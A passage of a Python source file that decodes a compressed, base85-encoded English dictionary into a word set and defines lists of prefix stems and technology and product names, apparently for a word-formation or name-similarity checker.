Nt@a#^f0!7yHJcr8bf@2Z_M4K#lj4McC?FoWyRdNOmSf^_nZoUYHH}WnNj28RtSW+r_z7oC&|-
NKzv+d!>TdB60z=gzsn8Yo`%u$NyCr(vzC_I&ipUc?IUhC;{}wO;O;%Pya2Yn`LNmdTg31~lKBHoCQee)AHIf;=}B~Zyf3T&=+CK
qM4QuAQSSo%>A^@8vu&y-!Imlpz}#>c6ifNQjGHYXw%hl>`AQwV3m-
!96yCVp*uWxPcbz<sUZYScqi}r=ZRcW`dQ16agbMRK?r#u}+!68pm(>F52@PzI#q#Vk*~#}FOmFG)hth(^oR({X^`UWBbAYdCFG5
%D&#idNB_L=0(O5z+GvYdi8)x&X8PuW)oBTgOXQ^VM-OYq=W$Kn=-g8T10p!FbUKV+QZ}6n+bZGm(U;7++g~dNScuZC`-
{v%fJ8*GdkUEWbPnDyXACx5TUDZU&ZnPvY$7Ef+2XoYTxs`YqrLu0BXpJwADG92xFK#B7-
mRpdWDRdG3u(P75%uFHM$BfRfpcK8p!wV!Uotn=%V3AUUc*7Fc)(8D;F<s%(<q!4wWyWbTO4Nhw&{I$C8_tr%OOeR!MHs!eP=FVO
}%!BiCI-HcG843JTM-Io4d7;LhaiuoMA)a2>~*1J|PtiHRPy2ZLMOr0e-nS9*W*XeH{~7TeF<V86wkPV~TF?bZ~WXt$}63-
g%;P1Jl2*GHNY0qj}k0F}E#J-
wP$Lo^Q?USwJK|<6uTDeBWGcG~mm=hT(B3g<$re9DM^_G^>@0?)x;A;_L4RGTDd7bru%$QoU<+Zrr#(5&~iYHB-ywVL8yOyd3tt3
B*cluL?z<E47la(cmd6=|C43SXfaa=IKzw!yFs_O<7F;vzC+~0h_VbvX?)lC3?7MyS7jS6H4>WmW4BuBIcME!X|p_q-
=1%Dtp>;ngDlQY<|8CD0$+fTD-
+`b;1EWGnkX|{lpz1Ydlle{UqZd1f>?;esAVZ_9ND=n8g`7a7U0rcH_P1ccH~Flc_$FL(u59<w36>@i2E7DyB*fWXQ>IF$4YX|5=
;GU-Mj|@Oi%ipGs<&EVQ`xVL_rP^y&yIG&uyup#~@O;1`9u@=j3)p3-
RPV+_}IyEO(v|D}M0i6=xO>`)re$UKw=_ezo`5ju)=$kCf(0j!e%R_nOBJ?cqPbyGTn3ta^Z%Jcl2jvZ5OYPHF&oNVD)GN*npU_7
@-r#kYKx~REKFW<6_Vpz;#|1~?Ybf&W;6}tdQj&L+SC$>0+Vq%-
xEuA#O1NQ?m{7YAUo5hrU4awZ1=d}J&V`bGbiGmYG#d&YkIpgbkh^4WR2Pf6CKdOh$WE-
38afn9e^OlR=n?+Oj#6YdY96RH)o;oEZ<4|0p+KF-7-0q#ig^H?SBHYoe&d<cV&Ron5AxNhH9fn?<Y-
R_MTkHg()3~Ir93*#%P=@_bua*1E7$y5J-
56*A1n%fbvwcPIO!0@(Tz$2an&V$QVD<p1g@{7C^t&|v`#G&XlQa;S;YhTkHXW}Rn5Wo2A`+AM98Llww((RXP|7Uwy*dQMv%%z_|
KbGVkK2iIhruxI!&)g{$ob%cw-
@!DKL_rXLQTG(zIM3JCJ}3+P4(e6T$qO%zF5mqk;HU+iXGo1`z>%>+_&YIhh~JolNf@<tk+gNOEPIE5*QX{`nC&`kh&+wf<&^vn?
(GO><2TK+}&+NAhLxRB}Npb5NwVtaA|!<o7blXYVYEoJtL6LXCS+!H55Fkcw&>Q(BXLd>UO<u_Lo%$T5TMd0MZcMiG2#lG-
@*(eV|HD{?xqx&>`%-
9c<jW#Br4S3*n662Nf<IrO0CFxP7sX{9N>ddyHQL+X667jHqMZFQEw8YB|Mm8oKpPz^Z@q!z6}|bkJJMAY-bBGbYm{hPiPZ=h<{G
%j(XQ$yT}%z&7qqVPG8$$mrwr1b1t8p;ycNkexuO^BiZnYu2<=d%>1O?2;5eo_tj^&N1(XPxh7A8SnMtho}v#<OJ0(?yRh7AGjCQ
QtoOrXVC3PecdaZWuamt+6Q-_$%tSc!N&;JhmB5+o%Hy17XYMgp+!E?I&@(e#^QCGWR+$8Y-d^$aiir;f+v_oo#;O~we4-
f#UhSp(xMlpjjKG}SSC}2f#J}Dqv@O?EwT|G<BiVMCs%`bvca=eMi~;9525P++aeK8HF_-
r$*i@S`Hwl|y5G+$F_ah$hGY}o(?!>JVGNN)aPH00)tpUp>`Tv%{QtVHEWvGDN&fpZU7{A(aVQd!Xpsbmi)88agNVoksq)N^Uq8D
_3kW1~iG{4e&w{X6&gs%z#%v%Zdy?;a7>x%V;g6dBP(juCZH#W<BzE^Gy`<CRbWj1u*ZvlQDdfoZKl##8M<8u1bSveV(!R94W;dF
^x}?|<4Z4dnbf%Eu;4<E)bsc)?<?ZELG19%)gQkD=4{5Fg;UmIFeBb1!g$}Gw8#46`X`XpI(s{3!t_)443BhBrE!h&(hNcnRm*FA
x5<o8@Wt!DXM7pCSO4ktC^p{E|DD4N1Q+yGPEk@q_RiG~Nmd`K4IvlE{m6!drc9gnR`hWavysdRGnJW<HQ?s{LdW4Rcr`?qNEhuk
*Ja0vsG|qg1JZmXuIt&Cmg21$0TOK|1U6|goeYHwyJi|IewQiD<zC}TJX+e2Je71Iy@x_aptdGy~d762WD#ukE%p(NuE1Bym7oP#
Jme8`m8wqSf{dkr^nFfs!np$Erq}ZwqYxbtf#dpGf>Y|pF=q{&USCYCzU_J@=rJ{QzrV=eM4l$`rW_!7c<^02u#x2HV`*NqD(N9d
+(A;e_?Oi&${}E30KMQNkv}LqSXZA{<27xu0Qo$YL#HPbh&Tfq!)!ih4xIbEX6NDBG2R<G?GP_?~&7NC9-
MU4719h}wix_OyKu?{F-
g!jQ$#y_XdH=y(76sMJiT)L$c}q5<XfK#UA?Wn;c6>74Gst$wA;DdBu65e)1kSLn(&n*FFxk6}Cr+N)IQIDeY^XV6+hxv7=$Izqo
X3-~88{aG%L9!zTU5HVQ^$*F-OxwQp>~|<qQkKpte4Aa3Ocl7GvG7K=1{%rlomHM=Y5F3$PC2<4LMTQ$(Yyn)V2e|kL~cWp8s-
8`-3yNW5zQ0L<em-TtcnR{lpzNBD32urogT2>%IK?Z;^;oU?dYz|4A$pX0AeArUGncRfjkcFS8<JKQF{HRW{m_u<kDQ0+pR*A>9m
%g#NI!m;#ocR*I8ZC>DK9Q%?N#)gYj|RvwPj`A`FcUF0tUeFU&FUp4ec#swn}v|<sR$CBt6HeK*>+mQB+ToZN`DN|w~P5I*^9OH#
j6iBbg499FgQeZ$<*mSb4!L<V%v`|X~I+%E8=bGuM5+_OO(Zp7oujzgwMa+ceN4aI5!$`%@Rw{*fK<q_jA+3TKu%Z!}g2o`}0GV+
4xuhaLb#Z3H@rox6nQBl-l%K~AeSe&a^wboH@Dp{4-!y2g4foSh6eT5$Jm_u1e?kXAD#B?=(MG8$gd)sd%6C#JyOGuFn~t2rtS-
=}C|dEJdh$0Q=h+N=Wgv#*l^FEz*&tsjVJTZf?Ns^z#n=(TIF*gS^1$ligDsuOU7(&}Qf%c&Pp529UCC=+;CgOyRd}TbUub2x05v
Ud72P!{i7)w?i%_bC4f%%Itd-H3knI}W7@j?mN=*QIKtFpX`+ww6fppI{K*)_|-
;nwt+5?tzi_vz#QMzl1o0_Vu5pXiNF5%r~^z>@UnYR4rzIP?nBJ?SZmKYsCC`M!=i|0EV1Q$0P1_bOD8Y!5dTs`^cGNld9ssFeAh
v4em7=b2PMe|7OB?+9eAs0E-JqlX%$CZXorCEIJE-7i#YLsURHbn^)9ER2ulaC{0;iVIl&Lclw-FWK*f41~|<ikJowkg4-
*Hiw^doKMcRMreKwKWmuFxk5p!{WQ;C;6sm>H~K$e=u#D%ByfJyVU*$91CKu7u{Yz3^>z@H?qFKXj0scvMZU5aMg^qMsJadC+3in
JYp<^P8A=>zKhi;d+WaOo#ygU$6?54;BXFHkBSm2W5a)^+Q2dLQ=jk|kIOi+bv~mbg@;>*RMtkyqeQjs(z-
N6gnoD8qjwZ(|2D4w;evVs3{Sl4wH!O|nBlF|fafYu1`dk33tw#EtDKlJ{eI$(mq}DwU~2BW!$WQ+T{G3!x)1$FpD8_YD9axP#GD
h}ojTcJbO_lI%Hn-
y@^P?y9I;KqRi~fNKcqFBLT{UgvfReCKZcZlRw?<S;@SAXPqPM~SeopB=Q4%EnseN5g$Vx7D?2IiZ6OR|y)8{HFw!_JH4h@Z272}
!rVWkogivC`E6Dkrp2!>Rh=CTogxV=tfE@-
JmEn$oEXwf~S}g+KX@n~0$cEKttBdo?RQf#}wQ*<^&raH?)ocw){C>wBdEzGZO_L(nwI`pKR$53HQ}Ay2lgCy>UnnHu!-
7PNQQ<P4b)nP-NUxSo55V*jajMR<-CM${UleML+9`tnLWb?^^XHc%21><>S%`O#-
AR&bbnX;fQpjbzD7vAIulyx{^YNq_bb;k~$W}r`y6Xn`AGQLUN31e{s~|sTRx$=va1pF$TBrRT^iJP3(eI_*L3GoMwJ#_ksN{XYf
o=6TN#BB)>kgMKXY{etMev9=JY7b!{hIB@ZFmP9^#7ob$eRUX?WJ4DKuO_drYlq&*#GdE1$~%SE$Q~Pd#%y!rEM}VF4aM?Z60KpD
7?dJBF}7LX)lf4NemdgnDGA%rcp%x7!D(sYf147|4Ika{V+6H^ohE8yyz=n5y}>L1vp*p+kwAIXGR7k?kn~KC7+Zo%Gq3*E@&75Z
LA!7ZHwuyDzd5*g%r_s*M^&4F43J;aM1bAYCijb_?jyAt3O~}59yF7MIsH_AM-cUjy{E(AzFTguth3dN<7vS?9iOGZ_~x6pZl}$u
}%Z~-1amGThKp1?W?&qnyYhv{kSsG`ClpLr*Ro9zf&&PJ`8M1(Y2GI5?9{}_NvA>-
_IlmZ~b`05N0<G$W6{OkFTF{62_0lIDe8f^}NCUo3<FcgRY&vZ#XFcRR7OH$$?9=9-
@{^$qw98vXN5CWgE7?^0ToY(w0we2;tJ@7rA}%#3xxu^*j%E%M>Lz)afB`-
HNyczwN6}g|7W0cf6tb#BU0AX1b5{57HyP%eI^^N{`W*8ERo^hbKm&?1H6Y`5$w~lp#x<CmkM3vC?L<G#!TrGg<tliA~`vSLq3rM
8iX}V9#B-
2Uj=Sz(zQQ)Ur^VW{4p0HB$A+&01B<pc8U2#RrDIf%=GhX*$4>spk!~Z>|K1BVg6>FFQ8(t!+xp*zILQi{gv#)<i*ZK?R2=m)Vn)
ljb=B_AF_sb;t)b+Od67_(`ANZt}Xp)nysH7JguQmBL~_i~W&eV7jW5b?aCjsBeLy@1p4#^FOPRX3H=c-
<eVs;F&18T9n=4cJQn>g;@ROv_8{b$pP0a&Or{tcA;*rwov--!a{j9>>;C;8NlSP$PH1&Yg%{x1(*LyCr#Estu}`K2Nnks-_UKZ<
;A#J|ApQY162xG_$^fSx<r{HSa>)LvFENJ?nkA=snLbnK(eGp{(=Q+g@Gt9!Jhf7)nZNs@5Bp5u3&Y8qo`DG@sg8*uodv0T;%k}B
2Nm%>k2i_ph_=o1mZ42sVSK)5ZfLp!5FO$=?M8tpMx}QqTc3ql?<{|<|^krti@dySV0&o7|PlO*!8z28@$Mackn`uC3j_8AvU~`S
+mW)qoH3Ghry13G)I`A+_AAHiC9rR!y<o$T}tq7`h#K}_F5_6dv7S!B_in1Cd4$z0RZAtA5~9%D>9}#B$%Ab>}g5y3}NPxE?!+Gf
V0cd={>kh2E{79y`o}DCw%ehSH=g@)SzRMFt?WOwfvU1HP56hBviyLM5^)$wyZor?C~R=U~actCR@c?WCmQ#J4kN)NMf}9yJxBNa
vbeHbZ8$YTfpN{p}luN8WGx>SY$4hPU|G3gGVn6C)K@UaE*3)4*ZB?Ilzj*eH9_{hTaZdmKo|Bopt>CS9FxgIiNR>55u1TSB~32U
4&hYRBMCf*-1ZicO~#~13lWYKN`x1y1Q6uWP{qe8|D-v!#8J`JJ`_Udh89bcG*CB;VAxj-
J$U;ju{$x=xx?Ey+Ct|UOG0spd3uP;6W!+n|AUMATy<ibT;bE$h0ZlTQ(~k!WOR()y_D1sXU>WiTV;V2bg;qTGBzHcnVvEq6(suh
P&&6!(5+z-b37VN3re+?@?E@Z%n9jcQ(xxm!Lm&ABoTo88jE9UW|Q`Y5*XouWI-
@flL5Y2W@d~d;<s=p{)QEmi>s4Ejp9%k<`Vmb+92^Wr491-yq#GH$c2)&xGkvIuTcZ+fL|EK7EE|_aD3Z7YXf5u0x-
7`O%Wahv(5XzvoR(XUM-W+bpaL8OvZsDs07uPuBBpl??{2Hhs}uFP526oOk3raJq;u&k`VmCQ^QAegL<XE?cA<M=(_pz@r-
E8e@S=ovi{k=zxQv>fEpH@ZSDN)~aOV9&l1@;9UgL8=dBqP~6nZhGf*Cyt61VIW0j}Kdkq@78{meQW8khO_`64yuM!7+cN(8dY{8
8CeZx)?@_u-pNNI()bD2-$D=J~=ccGkAF<v@I2$HlaX#zENtK^PCryPjDFeh36cF`43UWGfw!3_az08K~EyP*H)c^3-z^)-
;3llM#??CWkMyI8upeX=9#+&Ex?idVlk?vM>t^uQ-HPC=rz`tl;A@z7<f(W|z*9fF)%JXKLd>#J8Jg4J83&TceM3&72ps~xP7%=X
qoSoE;Wr>v@cr>61;HaZh6gjM{X+cOS$AuBAcIbv$KNLEWd^vb}O=|#S5GJn+uQZW8ez@rDXPfV18l3Vg8cbUyCm{j^vZb6Cj*c9
z&(U4;cBG9BSvl_MOU&;;Yrd9jDsOcCOl`RmEM+$36<e5!-(Gz@(;+|1+1hcD0H5F*5Eh!4W-
tB9&k#dWe(q#5lfASTGL&j}l8}1yDllipVr$HZ)FNe2ig8OF47qu|Q7au|gwLs>+NOW8o5*Z=+v{T>m9ipmpE-
2e5amgZ2l74zZ1icw%HP#gS;$algqYzUtIexUrix)3%|ol?Xv5m0K)ZzOeiL2j!j;8UaMctWMe`-
1vN9s3Ci=~4Kq=mXtS2X}SOxF{G#?>|Sj1|z@~f$HlXkMMgI?jAFbuG0e}5`B7J(LxDvGl$$sw>j!^bCB^Vj}OLzDo;2~ii*jUfd
ywO6W;S!;CWRLGfDcyGInP5}N93_G%4#xKrqeQYCkeOj-DE+vxyI-8J8pI?TgX*1HKG|*vO-
e@IJ1`Rm>QnwZC?<4{y%CwGq%1cC&S$cUymSbsLb0F>u?;{)?n`nri*Xq=2b9u9ndgJT2<<)fJ@L=|VJgJsuHF%9yXhj2~(GuJ&z
Qhd{qCx<)bfFT*WCUZ-p$|9!Jcn$y%^&>}r+4FHr6jyx*Z({+0RL{$XqHIu-
;IJEZ8pFb5xA##hX(S|QYC8WNon#d6Uku?IC59WGe0{>rB~O&ZS{CNcK)I0Nmls-
j4=WZMsdc{$z74{!udv%9Kp1b;}ivxM>OPtB}y+2f_cm}0>)VPLL@@-
PkvLu!ye^3M2<`1RyaL1n^|)<b*B+evIv{j+(N1ym6X_M&e8aYQd&I7G^3?*L=y46JxZ!aDf*MP9^RT>g)$QWYyz9~*t|Eg@mbo3
ymV@(e47?-
lvw=n<xCzCPGIj*b{2eO^Fh=TRiOtTkrbvJi2DP}@dwl@Y_?$9uPKwm+n9NV7gMIB3hRvhh5gi(#4$7`i%E|jIg%kh0wrEbtie(M
q>GYdC}f^XBq<xk!V9Fw_XqsRduhdj5|K{9Sy7OT5A|eQo(*igEQ{In8AlGLL{AOSky4Ha-
S~Z29&|z;mDG!R7ox&ta~=5^>9N`Ofp_Ea9hp<C!eWeMM?+WZ2?J&#j@SNWb_VI?gOi48L9*-?f5G*-
Ew%6J&#gC^Y(Ak$$Jsn@vVaD2{VD6WPFWkMWjb}mviHOXZuZS=8e(`VsCkGADQ1?)zVG-xifEBH`YB3U&QMaPSriMme<iAhuv0|x
y?*Dg^bRLMW|#I8fN&d=VP+8cd>OpDmEYJ%^km>4H7iQ7Zk1_e$C&@eliG=ULWiao+<GOGg4y(jDosU0Y)ul6yA0`RB%Xy=3-
7X2p!50OX=o@;UC%_74SpK+k^hD$B~7e1`URsg{0JUFwCtcP@JPi(1nrNR1W_Ga(w)5JdeZz5Z_Y{wWcl7m2fzvD`r4*pU_xpa0!
Z&HG+S}IgCJ6eO!?}ZdQ5wgocq=}-;jH6X*rLCX;5}hDS~-
kO3Fw`XEcH&7t~>NivsM6(QYAtd;!4eetM=YPmbivWh*8}iIskD9L#I7SUOW{p+QE|%Q<f@SHYGaI;{J_w3=~EbP}oaU9=-
g@VcOQt7BvqcMHJ|jGk_~YyNUaW7A}%t`%%a34&#%pKajrt9fs`l9SB4mveSYvlb#E&v+gqTRXi|hj0dVuy{dbj$#^rFH|T>8%X^
%Kyjo8!CV*-CLI7CXvkG7qvtq;C+s(M1r`-
7MT&i??o35zDmTB_LjCVa@xY=i$rYV$jvkFpHHt3ER};*ieu=s{t*f|EpAKKs#Mv$ugf2>kIKA^lT&2#qH)KC3-
<{Fb<4m)!Wx)jXLEHnEbR%FV!>5m`5S9uQ{Zl<7g7waH4XNCoOU5><yV-
~4&_Alj2QTm*pFa)2Ua3q{V#aW;+#7v!una^OQ59!X|1n{q3o?P;>7-
Zi>O}RdCB~O;(|#kzXIgwjKZCn1yVy}y)=p~DO?UP_04|2xmTQl&W{PVk+0h`{55EpicikulX^z{Nt)u-
#?>Oh!x)j=k0}8t3oMoHPJUo~<FI-^d{5~v%JLCJW@_ip1ltnky-
l5pOgUJ4NL(Tg}9ZCS~!&$p`OAd^g{vCzr#S83d)<b~<xnbM0V22mhE!L3Qas_`o?31b(fP$oJijFGiyeo-rowrX2E|FIg2g)W8y
b<`BUDDv?Hox2?{kjKNeaY&cISlh{^WEAKX@>eOn)HN?_Qpv!%pOfkYU0f+JCMb}6U2bQSB&!F;A=Ph*tDr+UXQzh_x8DwU>`Rll
yuWIN14zc!bSdG+LZL6G70P6t>ah{P<BFT4Zd^=Drf?`w4ZsWueN5H<Jy<(bY^9`+F?fZ#@fehbY*ymEASu|13O5dh)_zOiO`uSM
RZFm%EM8G9g$Z?>C_pbuNU*Hw9K%)Wxw29-pz4KO*=wB<CS2ynAPSXhVLR_1E`osy48PQoK<sEgdq?pRcbVO1oHb}I-
oEUGZz5TD~&krlX0%$XsQ8dQ(WmAJ>ASeUU*@E5AZ0i3yIP|=9$XthsGrD+t*4Opa2NFq(~9|t^$UcQSc%af(+F{631qo!d|<kF)
tD+vSi_k;}!h3cF93`8GI<SjV8|K47Wa*=S{lk0I??WU1kdXM#*WQR@&PLO-
B>Ov1Z;HJXkQT0)#46X$2~wofU@HnP|x){MhfHUz|U6H!FBY*h!axk0O@@<_hT1QZGXiCq(Hp!6%h{rs1}lhXe&zw^ES5+P~dt%0
l-mky*@kT1=!TFoC+E(#?EEJcivftpjW~V`I@I?O>A?X?z+z+Qe2r;TC9jfE>HKjqu7-gBQ|X*V`vQZmZ~`;M82^RpzH?&2Nta-
Sj<Y@;8S@>MZhM{~@m;T?XcZ>T=Q35>bJu`mJyAKL!DIDJYUN)ub#!5c&eYzBdp!{b1LCrm-
DEF^QK7VEE~0@O9fk6-q5MNE;{_dYN*}Od(8!%y+tzWQibI-t_lb4eYKwhu+6HitJ@>a4_dMMsvg%p~-
eY@Y+{5QREItF5n;{q>45d_3);gmAK1n+V{qcq<9R<8+(m0m;*^q%OPMZTXge~vXe=J0K$WPz@9^3zHuQ-
?WZCGctB34M1Q{Yc1Vo>n#Lo(=&Ot9YJFYMmNAjIYD@lz?#y@?H%`S+r;K8DT+FGL>qq8AiQ@`XF}U%BQtkVw&t48Gzlr=i4ytB_
JW@DoOT$1^FR9Z3>Mn>sjhTRKc<UDTgR@@1Kyf5jp9$r{ag7^cwJEErt(s~w3B?u7`U+ZVr9^GGu1_&USxfNsK*!1oQDks*9M(JZ
h+RNgU-mz3F6}h8bUYfi)Ri`TP+JZ|Oi4}pFbL_>*8TbTTDiA}m%VdX9TQK+aXp>Qv<81prh=M}Cax})dS^mTy0bC?c_^nfA5t(j
{d@N3PlU=)D@<$8=eD|_nz<cQR()UD5YM<rCuy9XoWN>l;pWK&30m3+$hahmh2oOZP%}R$^evnj%Y14>j<ur=8>gs3h_+URo)<Ng
;DtcWgO9~9qW*S1dnc+RGeu3bGodlC7vWV=dJ`(gYOjr9eX#8+;<>jS{<6L(dz=*~n;3)Ki1u&-
;07P+b%D&9;d8N<!j=&+`%g7$glY+a9EOoX4kQJtJV?L1@$8!k)n|QL|Cqt}bqp!I-
NglnI4tQi$8h?o0A?l|x7nt)yE_?Y<$WSi7=-
45|Dy|HG<j)E_o|3?Htq)E+cn4H<_l1r!foNYtBhOprePZ;x*d>ve_eu;gI!q0uE>i#a0PbQ+Z4P2kQ!&C<kd69-
Y@V&Zyv<CZ0mx2t?dSbs-
(o#X|h7VP6{eifc(wIFy@`V=}Gi^M)r8@y)lO)nVZUoENYwbL`0&eh`ao1X2+~rFH0op$Fb0~AywDK?xSG$L@pYP(^;F<iG)adjX
vpKGE07Ke=f<oQ4Fw4y2I=5FRCW#7mj8AW3?6~14s_%XFfG#{WgOW;kXfRJlT{BS;mXbCXIq#TQLBmH9J^ybdoeO1BHe$m}LAM{>
dRaQ8;0wg0}K#cqz9x$a;07#puZ-
g;dI)AxgO|<z=cf1hg`GSD~Zn`vE7AwJNpnE_BuM^hvHzH_B;8*`Tq%%Y0w;*R~~P`9}SzWQNhtuhZaJrGg4CpPLP2`>EmGC>H^6
KqygqpY&R;O=lc!uLyNjuL|F+!*ush>blfF?q*eUmDOA0_I%^T>M_--ze~Av3A@ls%i#H`4TlXurSKHgxdB@1?Mf7mJ(3v-
%6DcmWH`zXkEbH{5ioeWhF<yTo~SUjX&E>8LaHv*uNB!Y#Y+(8AcSS=YiTLZ=dHRO3TVVahsPj<{i&J&CZKDb<))E$jL_i1=|Bpn
?o36azs^TPOkz^0d5!!MfyPl|I!D9IYRDX%3A)0s;<R8L00eM{Q?u7OQx?<v(!C`6xYpA9e0ff9NUuHhJ)kpv&(<3fG~n4gQ*uYp
70+1dVT;=q3}#<!CWd>70(o*O711LK;^4b&08b2aXxuVnMNvzrR&q+IeoFD<ObZ0y32Umqe|sK805XtaG53{7QSZ6RFy}eSrVDGi
e=-BZJ+C3aK;bw`?RiMwuN9M&0-
jZOij4I~Y``fRS_p`ZR##ZJOJNG1%6osXKSx*F`Qd@IH{|}T<2JDg9)b9P47Cx$GDj|<x|uBW0KY>7RW*wi&>{3c<sT1iS(&yf7B
xs8IGQLHJxJ$`ya<|C`)7cS1P)$R=3?zBEtW@<4l8!vla)hwW$Eu*Y*)(%yFyX;HA)<K0W&pnnP-ZTLRI_l*(Ojo>%)_5p!SNJwF
>$^o4!6z{1q2v?=z0)jgsdt!N~AM#Dyoj9(>_XNZNyE)H?aQci)tE$6p!%kVHmhX${Br0J~<*+hJw=5C6ElBlt>r@gE{Qx`h;xzu
R2-lYGv);}apou6I`RfUwY}-zxtq1Hq)|)zCP4PaZr)0k5m^*Z#hmGQT#>^zUrwRo%Rko;xJB54#+;G=SYBSumQjz}C-
0;Rmx+SjuP75S!p5OcIAPJEvQ=7m>q{8x2M#)6jf*VTyMFl5TM%-NnboHseUIHA813)gXakc@`O*R0~BvLSY4?jArie-`^74h`)-
ByGO(O=nF>PUzPW?TpDCBNvR4=NMc>b^mE1EAi;Ev|G#b!VA#!F>zD*8I@1{mk~Bt1vk%`h+};*?6qPKk32tcfbg<>^^H;!N-
nq6n2dpI4kh&S^d{Iz@R}vOV!^(zuL;r6fCkids``3Sf1EBGf4+H>E4~cn30Kad74BW+IFYY4Qy^)Uxf&nq6lHw+Q^}1BBKuV>1s
_QYqnJLWZ$7Qnb%S2~>hb&$aKK*#mz^0duR9`*sk^U(=rEKfSFf4txE-v?U#&0fv2}BPJMkeaH<3Y1qEewkO9S(y}wa5(C^&;%`-
P8?QoL}|ELq(dwY-ME${k4_3p6uUQss%~Z4D85_Tk*YUD`Q8tn>mm*voNWdZjw(o;eTdW$k}!s3swWms#)8sc_;IiRGpe7&#ifs?
4}_%v(Dl11r{g~b#?$L<&T|N*Lc%i_)*G9w1Uq`i6~_sk>l>>_bml796@Z)REFBbngg>|;;=XH>Waqrb$6G+!uC(cuN16YRV)8?*
X7Ja8p5opO!s#;+8*)CQP=REr4dw)()SJ^V$tXFP?z%6llXRgP(y;z@7yv)@-
C!_V39}rq!p6sS`y`u+jyo`j?Ce*3J4Kqd3NLpjozQ!K02b<t3fApvJ>hDGhM1gKJ)7nznp$NPHp*s?3G#nn8b7x%$AlzwOr(M(D
0Al%f)jzH|y=3Xbd~TIB2<~Ai!1{7)22#n*Y5^_uQe^#+}vq7|w{fIus4-
8#W{;YJ^XF7V>!?DF$0a{9Nza&x<BZ4HRi97(15+8mk$Xb}t&S!pAcmDNMNydAVno(dLrqmLCYOmoNqo4iI8y&V$vkpgAe4zXst1
tJ?^6!hVt3N?NkIw3cKqJiv{cY`DGDofrayeN)`d%Buii%(`e07ACbXC8fFx3d#!McsNYT7oLGeWdh8&cj3zSyiyODX!YV<YMz`<
e8%WKRalqjXGrBxZ?Ul>Tr_>+N?9W~@U7Xs>}YM6RaUnu*dGGeyRnM0+S;*~^3`&$?c)5J@-
b~nVOn3*b}FdK(w%MF^chaJnGM~I{TFCmB|+cg>(eSq<B1{YBI+s7wM)0g*K~^m_P=f>Ky9HTey4>ArUd-
ryF28c7vJ1xS<OgIMHf4^-Pikn0a{@4v;"""
)


def _load_dictionary():
    raw = zlib.decompress(
        base64.b85decode("".join(_DICTIONARY_BLOB.split()))
    ).decode()
    words = []
    prev = ""
    for line in raw.splitlines():
        keep = int(line[0])
        word = prev[:keep] + line[1:]
        words.append(word)
        prev = word
    return frozenset(words)


_DICTIONARY = (
    _load_dictionary() | _FREE_STEMS | _COMBINING_STEMS
)
# Word-forming prefixes and target-derived stems: never
# productive cover, dictionary entry or not.
_PREFIX_STEMS = frozenset((
    "un re pre anti pro de ex in im non over under out "
    "sub super inter trans micro macro mini maxi omni "
    "poly mono auto tele audio cyber meta neo retro "
    "proto pseudo quasi counter extra hyper ultra mega "
    "multi semi hemi homo hetero xeno eco geo bio "
    "chrono photo phono mj mid journey midjourney"
).split())


# Lexical-gap tech stems: recognisable free stems the
# common-English table does not carry (kubernetesoid
# earned cover through the gap). Same eligibility as
# any dictionary stem, chunk segmentation included.
_TECH_STEMS = frozenset((
    "kubernetes terraform ansible gitlab golang nodejs "
    "tiktok figma canva chatgpt openai anthropic pytorch "
    "tensorflow keras numpy scipy fastapi mongodb postgres "
    "postgresql redis elasticsearch databricks joomla "
    "magento woocommerce solana metaverse nginx kotlin "
    "vuejs react angular vue node python java rust docker "
    "linux android ios google amazon microsoft apple "
    "netflix spotify discord telegram whatsapp youtube "
    "twitter facebook instagram typescript javascript "
    "html css sql api sdk cpu gpu ram usb wifi bluetooth "
    "ethernet server client database cloud devops "
    "frontend backend fullstack software hardware "
    "firmware kernel compiler runtime debugger algorithm "
    "encryption blockchain crypto bitcoin ethereum wallet "
    "token nft web3 chatbot prompt embedding vector "
    "transformer neural dataset model training inference "
    "quasar pulsar nebula galaxy cosmos asteroid comet "
    "meteor eclipse supernova quasars "
    # Full tech-stem inventory (review 6414423300):
    # etcd/snyk/oauth/cuda/jwt/ldap and the standard
    # platform/tool vocabulary, same eligibility and
    # chunk segmentation as any free stem; prefixed
    # forms are caught by the substring predicate.
    "etcd snyk oauth cuda jwt ldap milvus mpv qwik rocm "
    "saml splunk appveyor argocd caffe cesium d3js eslint "
    "istio ollama pixijs github bitbucket jenkins circleci "
    "travis azure gcp aws firebase supabase vercel netlify "
    "heroku digitalocean linode vultr cloudflare fastly "
    "akamai apache tomcat jetty kafka rabbitmq activemq "
    "zeromq nats pulsar flink spark hadoop hive presto "
    "trino airflow luigi prefect dagster snowflake bigquery "
    "redshift athena glue emr delta iceberg hudi dbt "
    "fivetran airbyte tableau looker powerbi superset "
    "metabase grafana prometheus loki tempo jaeger zipkin "
    "sentry datadog newrelic dynatrace pagerduty consul "
    "vault nomad vagrant packer puppet chef saltstack "
    "podman containerd helm kustomize skaffold tilt flux "
    "spinnaker harness gitops linkerd envoy traefik haproxy "
    "kong apigee postman insomnia swagger openapi graphql "
    "grpc protobuf thrift avro parquet arrow pandas sklearn "
    "xgboost lightgbm catboost jax mxnet onnx tensorrt "
    "openvino coreml tflite mediapipe opencv pillow nltk "
    "spacy gensim huggingface transformers langchain "
    "llamaindex cohere mistral gemini claude gpt llama "
    "alpaca vicuna falcon sora dalle imagen firefly "
    "leonardo ideogram flux sdxl controlnet comfyui lora "
    "qlora peft accelerate deepspeed megatron fairseq vllm "
    "lmstudio ggml gguf safetensors ray dask polars duckdb "
    "sqlite mysql mariadb cockroachdb tidb vitess neon "
    "turso minio ceph redis memcached hazelcast cassandra "
    "scylla dynamodb firestore bigtable spanner cosmosdb "
    "couchdb arangodb neo4j tigergraph dgraph surrealdb "
    "edgedb faunadb convex appwrite pocketbase auth0 okta "
    "keycloak authentik clerk stytch metamask walletconnect "
    "coinbase binance kraken bitstamp bitfinex huobi okx "
    "bybit deribit uniswap sushiswap pancakeswap curve aave "
    "compound makerdao opensea rarible blur solana ethereum "
    "bitcoin litecoin dogecoin cardano polkadot kusama "
    "avalanche polygon arbitrum optimism base zksync "
    "starknet linea scroll celo harmony near algorand tezos "
    "cosmos osmosis filecoin arweave ipfs storj typescript "
    "coffeescript ruby php scala groovy clojure haskell "
    "ocaml erlang elixir gleam swift objectivec cplusplus "
    "csharp fsharp perl raku lua tcl awk bash zsh fish "
    "powershell svelte ember backbone nextjs nuxtjs gatsby "
    "remix astro sveltekit solid lit stencil alpine htmx "
    "tailwind bootstrap bulma materialui chakra mantine "
    "antd vuetify quasar ionic cordova capacitor flutter "
    "xamarin maui unity unreal godot blender maya houdini "
    "zbrush photoshop illustrator indesign premiere figma "
    "sketch invision zeplin framer webflow bubble airtable "
    "notion obsidian roam logseq evernote onenote gmail "
